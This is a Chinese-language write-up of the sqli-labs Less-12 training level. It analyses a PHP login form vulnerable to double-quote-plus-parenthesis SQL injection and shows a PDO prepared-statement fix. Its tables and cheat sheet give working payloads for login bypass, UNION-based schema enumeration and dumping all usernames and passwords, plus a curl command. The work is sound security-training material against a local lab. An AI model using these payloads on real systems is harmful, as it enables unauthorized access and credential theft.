# sqli-labs Less-12 Writeup

- 日期：2026-12-27
- 环境：Kali Linux 2026.3 · Apache · PHP 8.4 · MariaDB 11.8.8 · sqli-labs
- 类型：POST 登录表单双引号+括号字符型联合查询注入（闭合 `")`；原关卡标称 Error Based，PHP 8.4 下报错注入不可用，改用 UNION 直接回显）
- 状态：已完成

## 1. 一句话结论

本关与 Less-11 同属 POST 登录表单、`uname`/`passwd` 双注入点的 UNION 回显型关卡，根因同样是字符串拼接、无过滤；区别只在第 57、58 行给输入套了双引号、第 59 行又套了括号，SQL 模板变为 `WHERE username=("$uname") and password=("$passwd") LIMIT 0,1`，闭合符要同时补上 `")`，`admin") -- ` 即可免密登录。

## 2. 源码定位

页面接收：`POST /sqli-labs/Less-12/`，表单字段 `uname`、`passwd`（`method="post"`，没有 URL 参数）

关键代码：

```php
41  error_reporting(0);
44  if(isset($_POST['uname']) && isset($_POST['passwd']))
45  {
46      $uname=$_POST['uname'];
47      $passwd=$_POST['passwd'];
50      $fp=fopen('result.txt','a');
51      fwrite($fp,'User Name:'.$uname."\n");
52      fwrite($fp,'Password:'.$passwd."\n");
53      fclose($fp);
57      $uname='"'.$uname.'"';
58      $passwd='"'.$passwd.'"';
59      @$sql="SELECT username, password FROM users WHERE username=($uname) and password=($passwd) LIMIT 0,1";
60      $result=mysqli_query($GLOBALS["___mysqli_ston"], $sql);
61      $row = mysqli_fetch_array($result);
63      if($row)
64      {
72          echo 'Your Login name:'. $row['username'];
74          echo 'Your Password:' .$row['password'];
79          echo '<img src="../images/flag.jpg"   />';
81      else
82      {
85          echo '<font color= "#0000ff" font size="3">';
87          print_r(mysqli_error($GLOBALS["___mysqli_ston"]));
91          echo '<img src="../images/slap.jpg"   />';
```

我的理解：

- 第 44 行只有 `$_POST['uname']` 和 `$_POST['passwd']` 都存在才执行 SQL，GET 打开页面只有表单
- 第 57、58 行先给两个输入各套双引号，第 59 行再把它们放进 `username=(...)`、`password=(...)`，拼成 `WHERE username=("$uname") and password=("$passwd") LIMIT 0,1`，所以闭合要同时给 `"` 和 `)`
- `'` 在双引号字符串里只是普通字符，`admin'`、`admin' -- ` 都只是查无此人（200 未登录），不会假阳性（`username` 是字符串列）；`admin"` 提前闭合导致引号错位 → 500；`admin") -- ` 闭合后用 `-- ` 把密码段和 `LIMIT 0,1` 一起注释掉，免密登录 admin
- 第 60 行 `mysqli_query` 执行，第 61 行 `mysqli_fetch_array` 只取第一行；第 72、74 行按列名回显 `username`、`password`（第 1、2 列），UNION 可以直接拿数据
- 第 87 行 `print_r(mysqli_error(...))` 没被注释，但 0 行时 `mysqli_error()` 返回空串、出错时第 60 行已抛异常中止，两边都看不到报错
- 第 50~53 行同样把每次提交的账号密码明文追加进 Web 目录下的 `result.txt`
- 本关与 Less-11 差异不大，都是 POST 双注入点 + 2 列回显的 UNION 回显型，只是多了双引号和括号两层闭合

## 3. 复现步骤

> 本关特点：与 Less-11 相同的 **POST 登录表单 + `uname`/`passwd` 两个注入点**，但第 57、58 行先给两个输入各套一层**双引号**，第 59 行再把它们用**括号**包起来：`WHERE username=("$uname") and password=("$passwd")`。所以闭合必须同时补上 `"` 和 `)`，即 **`")`**，再用 `-- ` 或 `#` 注释。
> 页面表现与 Less-11 相同，分三种：
> - 登录成功：200，回显 `Your Login name:<第1列>`、`Your Password:<第2列>`，底部 flag.jpg（1539 字节左右）
> - 合法 SQL 但 0 行：200，无回显，只有 slap.jpg（1452 字节）
> - SQL 语法/运行错误：500 断页（1320 字节，无 `</html>`），第 60 行 `mysqli_query` 抛异常中止
>
> 以下均已实测（本机 Apache/MariaDB，浏览器打开 `http://localhost/sqli-labs/Less-12/` 填表提交即可复现）。

| # | 目的 | uname | passwd | 页面回显 | 说明了什么 |
|---|---|---|---|---|---|
| 1 | 直接 GET 打开 | （不提交） | （不提交） | 200（1359 字节），只有表单 | 第 44 行 `isset($_POST['uname']) && isset($_POST['passwd'])` 为假，不执行 SQL |
| 2 | 错误密码 | `admin` | `wrong` | 200（1452 字节），无回显，slap.jpg | SQL 合法但 0 行，走第 81 行 else |
| 3 | 正确登录 | `admin` | `admin` | 200（1539 字节），`admin/admin` | 第 72、74 行回显 `$row['username']`、`$row['password']`（结果集第 1、2 列） |
| 4 | 单引号 | `admin'` | `admin` | 200（1452 字节），未登录 | 模板是双引号，`'` 只是 `"admin'"` 字符串里的普通字符，不报错也查不到该用户 |
| 5 | 单引号 + 注释 | `admin' -- ` | `admin` | 200（1452 字节），未登录 | `-- ` 也落在双引号字符串内部，不是注释，同样无效（不构成注入） |
| 6 | 双引号 | `admin"` | `admin` | 500 断页（1320 字节） | 输入的 `"` 提前闭合，模板尾部残留 `"` 未闭合 → 语法错，第 60 行抛异常 |
| 7 | 闭合（双引号+括号） | `admin") -- ` | 任意（如 `1`） | 200（1539），`admin/admin` | `")` 闭合 `("admin")`，`-- ` 注释掉 `and password=("1") LIMIT 0,1`，密码校验被绕过 |
| 8 | 井号注释 | `admin") #` | 任意 | 200（1539），`admin/admin` | `#` 直接注释到行尾，与 `-- ` 等效 |
| 9 | 恒真 | `") or 1=1 -- ` | `1` | 200（1537），`Dumb/Dumb` | WHERE 恒真；`LIMIT 0,1` 只取第一行，即用户表 id=1 的 Dumb |
| 10 | 指定 admin | `") or username="admin" -- ` | `1` | 200（1539），`admin/admin` | 让 admin 成为第一个匹配行 |
| 11 | UNION 回显位 | `") union select 1,2 -- ` | `1` | 200（1531），`1` / `2` | `username=("")` 0 行，union 行直接排第一，回显第 1、2 列 |
| 12 | UNION 三列 | `") union select 1,2,3 -- ` | `1` | 500 断页 | 两侧列数不一致 → 语法错，确认结果集 2 列 |
| 13 | 库名 | `") union select 1,database() -- ` | `1` | 200（1538），`1` / `security` | 任意表达式都能占第 2 列回显 |
| 14 | 枚列表名 | `") union select 1,group_concat(table_name) from information_schema.tables where table_schema=database() -- ` | `1` | `emails,uagents,referers,users` | 读 `information_schema`，`group_concat` 压成一行 |
| 15 | 枚举列名 | `") union select 1,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name="users" -- ` | `1` | `id,username,password` | users 表 3 个字段 |
| 16 | 查全表（单次取行） | `") union select username,password from users -- ` | `1` | 200（1537），仅 `Dumb/Dumb` | 结果集 13 行，但 `mysqli_fetch_array` 只取第 1 行 |
| 17 | 一次拖全表 | `") union select group_concat(username),group_concat(password) from users -- ` | `1` | 200（1716），13 组账号（两列各 13 项，含 `admin/admin`） | 把 13 行压成 1 行 2 列，单次回显全部 |
| 18 | order by 2 | `") order by 2 -- ` | `1` | 200（1452），0 行 | 按第 2 列排序合法 |
| 19 | order by 3 | `") order by 3 -- ` | `1` | 500 断页 | 没有第 3 列 → 语法错误，确认 2 列 |
| 20 | 恒假 | `") and 1=2 -- ` | `1` | 200（1452），无回显 | 条件为假 → 0 行 |
| 21 | 报错注入 updatexml | `") and updatexml(1,concat(0x7e,database()),1) -- ` | `1` | 500 断页，无 XPATH 文本 | 第 60 行抛 `mysqli_sql_exception` 中止，走不到第 87 行 |
| 22 | 报错注入 extractvalue | `") and extractvalue(1,concat(0x7e,database())) -- ` | `1` | 500 断页 | 同上 |
| 23 | passwd 注入（恒真） | `admin` | `") or 1=1 -- ` | 200（1537），`Dumb/Dumb` | `uname=admin` 正常闭合，`passwd` 闭合后 `or 1=1` 恒真 → 第二个注入点同样可用 |
| 24 | passwd 注入（指定 admin） | `admin` | `") or username="admin" -- ` | 200（1539），`admin/admin` | 同上，条件改写 |
| 25 | passwd 注入（UNION） | `admin` | `") union select 1,2 -- ` | 200（1531），`1` / `2` | 拼成 `username=("admin") and password=("") union select 1,2`：admin 密码不是空串 → 原查询 0 行，union 行排第一；`LIMIT 0,1` 已被 `-- ` 注释 |
| 26 | 单引号恒真（无效） | `' or 1=1 -- ` | `1` | 200（1452），未登录 | 单引号闭合不了双引号模板，整串只是普通字符串 |
| 27 | 先正常闭合再恒真 | `admin") or 1=1 -- ` | `1` | 200（1537），`Dumb/Dumb` | `username=("admin") or 1=1` 恒真，取首行 Dumb |
| 28 | 附带日志 | 任意 | 任意 | `/var/www/html/sqli-labs/Less-12/result.txt` 追加明文 `User Name:...Password:...` | 第 50~53 行同样把提交内容明文写进文件 |

## 4. 原理解释

1. 本关第 57、58 行先给输入套双引号，第 59 行又用括号包住：写完整 SQL 模板并标出闭合符 `")`。为什么 `admin'` 和 `admin' -- ` 都是 200 未登录、不报错，`admin"` 却是 500？为什么 `admin") -- ` 能直接登录 admin？和 Less-11 相比闭合差在哪？
   答：第 57、58 行 `$uname='"'.$uname.'"'; $passwd='"'.$passwd.'"';` 先给两个输入各套双引号，第 59 行把变量放进括号，MySQL 实际收到的模板是 `SELECT username, password FROM users WHERE username=("$uname") and password=("$passwd") LIMIT 0,1`。闭合必须同时给出 `")`：`"` 关闭字符串、`)` 关闭比较括号；Less-11 只需 `'`，本关多了双引号与括号两层。`admin'` 和 `admin' -- ` 拼成 `username=("admin'")`、`username=("admin' -- ")`，`'` 和 `-- ` 都在双引号字符串内部只是普通字符，不报错也不是注入，只是查无此用户 → 0 行、200 未登录显示 slap.jpg；没有 Less-4/6/10 那种假阳性，因为 `username` 是字符串列按字符串比较，不像数字列 `id` 会把开头数字隐式转换。`admin"` 拼成 `username=("admin"")`，输入的 `"` 提前闭合后模板自带的 `"` 又开了一个未闭合字符串，引号配不平 → 语法错，第 60 行抛异常 → 500 断页。`admin") -- ` 拼成 `username=("admin") -- ") and password=("1") LIMIT 0,1`，`-- ` 注释掉模板剩余的 `") and password=("$passwd") LIMIT 0,1`，只剩 `username=("admin")`，跳过密码校验，直接回显 `admin/admin`。
2. `") or 1=1 -- ` 回显 `Dumb/Dumb`，`") or username="admin" -- ` 回显 `admin/admin`；而 passwd 侧只填 `") or 1=1 -- `、uname 保持 `admin` 也能跳过密码。为什么两处都要以 `")` 起手？为什么 passwd 注入时 uname 不需要再闭合？
   答：`") or 1=1 -- ` 拼成 `WHERE username=("") or 1=1 -- ") and password=("1") LIMIT 0,1`，`-- ` 把后面的 `") and password=("1") LIMIT 0,1` 整段注释掉（LIMIT 也没了），剩下 `username=("") or 1=1`；`username=("")` 为假、`1=1` 恒真，OR 结果恒真 → 返回 13 行，PHP 只取第一行 `Dumb/Dumb`。payload 必须先写 `")` 才能提前结束 `("...")` 这一对引号和括号，让 `or 1=1` 落到 SQL 代码区。`") or username="admin" -- ` 同理，条件是 `username=("") or username="admin"`，只命中 admin 一行 → `admin/admin`。`uname=admin`、`passwd=") or 1=1 -- ` 拼成 `username=("admin") and password=("") or 1=1 -- ") LIMIT 0,1`，`-- ` 注释掉 `") LIMIT 0,1` 后按 AND 优先等价于 `(username="admin" AND password="") OR 1=1`：括号内 password="" 无人满足为假，但最后的 `or 1=1` 恒真 → 13 行，取首行 `Dumb/Dumb`；说明 passwd 侧独立闭合即可注入，uname 照常填 admin 即可。`' or 1=1 -- ` 里的 `'` 在双引号字符串内只是普通字符，整串成为 `username="' or 1=1 -- "` 查无此人 → 200 未登录，和 4-1 的 `admin'` 同属“闭合符写错”。
3. 本关页面三种状态：登录成功（200 回显两列）、0 行（200 无回显、只剩 slap.jpg）、SQL 错误（500 断页）。本关第 87 行 `print_r(mysqli_error(...))` 与 Less-11 一样没被注释，为什么 0 行时页面仍没有报错文本、出错时也看不到？三种状态分别对应哪一个判断？
   答：`admin/wrong` 是合法 SQL 只是 0 行：第 60 行正常执行，第 61 行取不到行，第 63 行 `if($row)` 为假走第 82 行 else，第 87 行 `print_r(mysqli_error(...))` 确实执行了，但此时没有 SQL 错误，`mysqli_error()` 返回空字符串，`print_r("")` 输出为空，所以页面只有 slap.jpg、没有报错文本（不是不 echo）。`admin"` 在第 60 行 `mysqli_query` 就因语法错误抛 `mysqli_sql_exception`，第 61 行及之后（包括第 87 行）都不会执行，所以同样看不到报错文本——两种“看不到”的原因不同：一种是执行了但无错误可输出，一种是根本没执行到。三种状态必须结合状态码/页面完整度判断：200 完整页且有 `Your Login name` = 查询成功有行；200 完整页、无回显且只有 slap.jpg = SQL 合法 0 行；500 断页（无 `</html>`、flag/slap 都没有）= SQL 报错、第 60 行异常中止。单看“没有 `Your Login name`”不够，因为 500 时也没有。
4. 第 59 行写作 `@$sql="..."`，第 41 行 `error_reporting(0)`，第 60 行 `mysqli_query` 才真正执行；`") and updatexml(1,concat(0x7e,database()),1) -- ` 为什么是 500 而不是回显 XPATH 文本？`@` 和第 41 行分别能管什么、又不能管什么？这和 Less-5/8/9/10/11 报错注入不可用是否同一套原因？
   答：第 59 行 `@$sql="..."` 只是把两个输入填进字符串并赋值，不访问数据库，不会产生 SQL 错误；`@` 是错误控制符，只压制紧跟它的表达式产生的 PHP warning/notice 显示，管不到第 60 行的 `mysqli_query`，而且它本来就压不住 `mysqli_sql_exception` 异常，所以这个 `@` 实际空转。第 41 行 `error_reporting(0)` 只控制 PHP 是否报告/显示错误，既不阻止异常抛出，也不能让脚本继续；第 60 行遇到 SQL 错误时（PHP 8.4 默认 `MYSQLI_REPORT_STRICT`）直接抛未捕获的 `mysqli_sql_exception`，脚本当场中止，第 61 行和第 87 行 `print_r(mysqli_error(...))` 都不会执行，所以 `updatexml` payload 只得到 500 断页、看不到 XPATH 文本。`updatexml` 与 `admin"` 的差别只是前者语法合法、在函数执行期报错，后者在解析期语法错，但都在第 60 行变成异常并中止，和 Less-5/8/9/10/11 报错注入不可用是同一套原因（`error_reporting(0)` 压显示、异常中止走不到 `print_r`、`mysql_error()` 旧函数已移除）。
5. 为什么 `") union select 1,2 -- ` 能把 1、2 分别显示在 `Your Login name` 和 `Your Password` 后面？本关为什么不需要像 Less-1 那样加 `-1`？`") union select username,password from users -- ` 为什么只看到 `Dumb/Dumb`？`order by 2`/`order by 3` 分别说明什么？`group_concat` 解决了什么问题？
   答：第 72、74 行 echo `$row['username']`、`$row['password']`，键名来自第一条 SELECT 的列名，所以 `union select 1,2` 的 1、2 分别补进 username、password 两列，正好显示在两个回显位置。Less-1 的 `-1'` 是让 `id='-1'` 查不到行、union 行排第一；本关填 `")` 后原查询 `username=("")` 本来就 0 行，无需 `-1`，union 行自动排第一——但若填 `admin") union select 1,2 -- `，原查询命中 admin 行排在前，只取第一行仍回显 `admin/admin`。`") order by 2 -- ` 合法返回 200，`") order by 3 -- ` 因结果集只有 2 列、报 `Unknown column '3' in 'order clause'`，第 60 行抛异常 500，由此确定 2 列。`") union select username,password from users -- ` 实际返回 13 行，但第 61 行 `mysqli_fetch_array` 只调用一次、只取第一行（无 while 循环），故只显示 `Dumb/Dumb`；用 `group_concat(username)`、`group_concat(password)` 把 13 行压成一行两列，单次取行即可回显全表。
6. 修复时为什么要把第 57、58 行的 `$uname='"'.$uname.'"'`、`$passwd='"'.$passwd.'"'` 一起删掉、直接交给 `?` 占位符？如果参数化后仍保留第 57、58 行的套引号，会出什么问题？两个字段是否都必须参数化？
   答：修复时第 57、58 行 `$uname='"'.$uname.'"'; $passwd='"'.$passwd.'"';` 必须删掉，第 59 行改为 `SELECT username, password FROM users WHERE username = ? AND password = ? LIMIT 1`，再用 `$stmt = $pdo->prepare(...)` + `$stmt->execute([$uname, $passwd])`。因为 `?` 占位符代表一个完整值，引号由 PDO 负责；若保留套双引号，绑进 SQL 的用户名会变成带引号的 `"admin"` 字符，谁都匹配不上；若写成 `("?")`，问号又会被当成普通字符串而非占位符。预处理在 `prepare()` 时就把 SQL 骨架解析定型，`execute()` 只把用户输入作为纯数据绑定，`") or 1=1 -- ` 这种输入只会被当成一个普通用户名字符串，整句语法结构无法被改变，所以注入失效。两个字段都必须参数化：若只参数化 `uname`、`passwd` 仍按原样拼接，`passwd` 填 `") or 1=1 -- ` 可使 `WHERE username = ? AND password = ("") or 1=1 -- ") LIMIT 0,1` 恒真回显 `Dumb/Dumb`，填 `") or username="admin" -- ` 可回显 `admin/admin`；只要 SQL 里还剩一处输入拼接，整条语句就不安全。第 57、58 行套双引号加括号不算防护，它只是换了闭合符（`'`→`")`），不是参数化也不是转义，多试两次即可绕过。

## 5. 漏洞根因与修复

- 根因（一句话）：第 59 行 `$sql="SELECT username, password FROM users WHERE username=($uname) and password=($passwd) LIMIT 0,1";` 把两个用户输入（已经套过双引号）直接拼进 SQL（字符串拼接而非预处理），闭合符是 `")`。
- 修复：把第 57~59 行的字符串拼接（含套引号）换成 PDO 预处理，两个字段各用一个 `?` 占位符（`"`、`)`、`-- `、`#` 都不再需要）：

```php
$uname = $_POST['uname'];
$passwd = $_POST['passwd'];

$pdo = new PDO('mysql:host=localhost;dbname=security;charset=utf8mb4', 'sqli', 'sqli');
$pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);

$stmt = $pdo->prepare('SELECT username, password FROM users WHERE username = ? AND password = ? LIMIT 1');
$stmt->execute([$uname, $passwd]);
$row = $stmt->fetch(PDO::FETCH_ASSOC);
```

- 第 57、58 行套引号的赋值在参数化后还要保留吗？如果留着会怎样？
  我的回答：一定不能保留。`?` 已经代表一个完整值，引号由 PDO 负责；若留着第 57、58 行，绑进 SQL 的用户名/密码会变成带字面双引号的字符串（如 `"admin"`），谁都匹配不上，登录会全部失败；若写成 `username = ("?")` 则问号落在字符串里，不被当占位符。必须删掉第 57、58 行，并把第 59 行改成 `username = ? AND password = ?`；两个字段必须都参数化，只修 `uname` 时 `passwd` 填 `") or 1=1 -- ` 仍可绕过。
  第 50~53 行同样把每次提交的 `uname`/`passwd` 明文追加进 Web 根目录下的 `Less-12/result.txt`（权限 644），可被直接下载，应删掉或移出 Web 根、限权 600、不记密码并轮转。

## 6. 收获与遗留问题

- 收获：理解了 PDO 预处理的原理——`prepare()` 先把带 `?` 的 SQL 骨架解析定型，`execute()` 只把用户输入当纯数据绑定，不再把输入当 SQL 代码解析；也理清了本关的闭合要同时补 `"` 和 `)`，以及为什么第 57、58 行套的双引号在参数化后必须删掉。
- 回看：什么时候该闭合、闭合几个符号（引号层数 + 括号层数）还要多练；`")`、`'`、`"` 分别闭合什么要按模板逐字符配平来判断，不能靠记答案。

## 附：payload 速查

> 仅用于本地靶场 `http://localhost/sqli-labs/Less-12/`。两个输入框任填一处都可以，另一处随便填（下列默认 uname 注入、passwd 填 `1`）。

| 用途 | payload（填在 uname 里） |
|---|---|
| 判断闭合 | `admin'`（200 未登录）/ `admin' -- `（仍 200 未登录）/ `admin"`（500）/ `admin") -- `（200 直接登录 admin） |
| 免密登录 admin | `admin") -- ` 或 `admin") #`（passwd 任意） |
| 恒真取首行 | `") or 1=1 -- ` → `Dumb/Dumb`；也可填在 passwd：`") or 1=1 -- ` |
| 指定 admin | `") or username="admin" -- ` |
| passwd 侧注入 | uname 填 `admin`，passwd 填 `") or 1=1 -- ` 或 `") or username="admin" -- ` |
| 探列数（回显位） | `") union select 1,2 -- `（回显 1、2） |
| 数结果列数 | `") order by 2 -- `（200）/ `") order by 3 -- `（500） |
| 库名 | `") union select 1,database() -- ` |
| 枚举表名 | `") union select 1,group_concat(table_name) from information_schema.tables where table_schema=database() -- ` |
| 枚举列名 | `") union select 1,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name="users" -- ` |
| 一次拖全表 | `") union select group_concat(username),group_concat(password) from users -- ` |
| 查单条 admin | `") union select username,password from users where username="admin" -- ` |
| 报错注入（不可用） | `") and updatexml(1,concat(0x7e,database()),1) -- `（500 断页） |

发送方式（POST，不能用浏览器地址栏 GET）：

```bash
# curl 表单提交；参数里的空格由 --data-urlencode 编码，服务端解码成空格，-- 后才能被识别为注释
curl -s --data-urlencode 'uname=") or 1=1 -- ' --data-urlencode "passwd=1" \
  --data-urlencode "submit=Submit" http://localhost/sqli-labs/Less-12/ | grep -o "Your [^<]*"
```

> ⚠️ 坑：① 本关是双引号 + 括号模板，闭合必须是 `")` 整体，只写 `"`（500）或只写 `'`（无效）都不行；② POST body 里的注释是 `-- `（带空格）或 `#`，不要写 `--+`（curl `--data-urlencode` 会把 `+` 编成 `%2B`，注释失效变 500）；③ 第 50~53 行会把每次提交的 uname/passwd 明文追加进 `Less-12/result.txt`。

要点备忘：
- 闭合方式：`")` + `-- `（带空格）或 `#`；`uname`、`passwd` 两处都能注入
- ⚠️ 这关的坑：① POST 表单，GET 打开不执行 SQL；② 模板是 `username=("$uname")`，闭合必须写全 `")`，只写 `'` 是 200 未登录（无效）、只写 `"` 是 500 断页；③ `admin' -- ` 不报错也无效（`-- ` 落在双引号字符串里）；④ `admin") -- ` 注释掉的是 `") and password=... LIMIT 0,1`，密码不校验；⑤ 0 行时 `admin/wrong` 仍执行第 87 行但 `mysqli_error()` 返回空串，出错时第 60 行异常中止走不到第 87 行，两种情况都看不到报错；⑥ `") union select 1,2 -- ` 的 1、2 分别对应 `$row['username']`、`$row['password']`，查全表只显示第一行，要用 `group_concat`；`order by 3` 报 `Unknown column '3' in 'order clause'`（不是“超列数上限”）；⑦ 修复时第 57、58 行套引号必须删掉，`?` 不配引号；两个字段都要参数化；⑧ `result.txt` 明文记录提交内容
- 页面判据：200 有 `Your Login name`/`Your Password` = 有行且回显两列（flag.jpg）；200 完整页、只有 slap.jpg = SQL 合法 0 行；500 断页（无 `</html>`、无 flag/slap）= SQL 报错，第 60 行异常中止
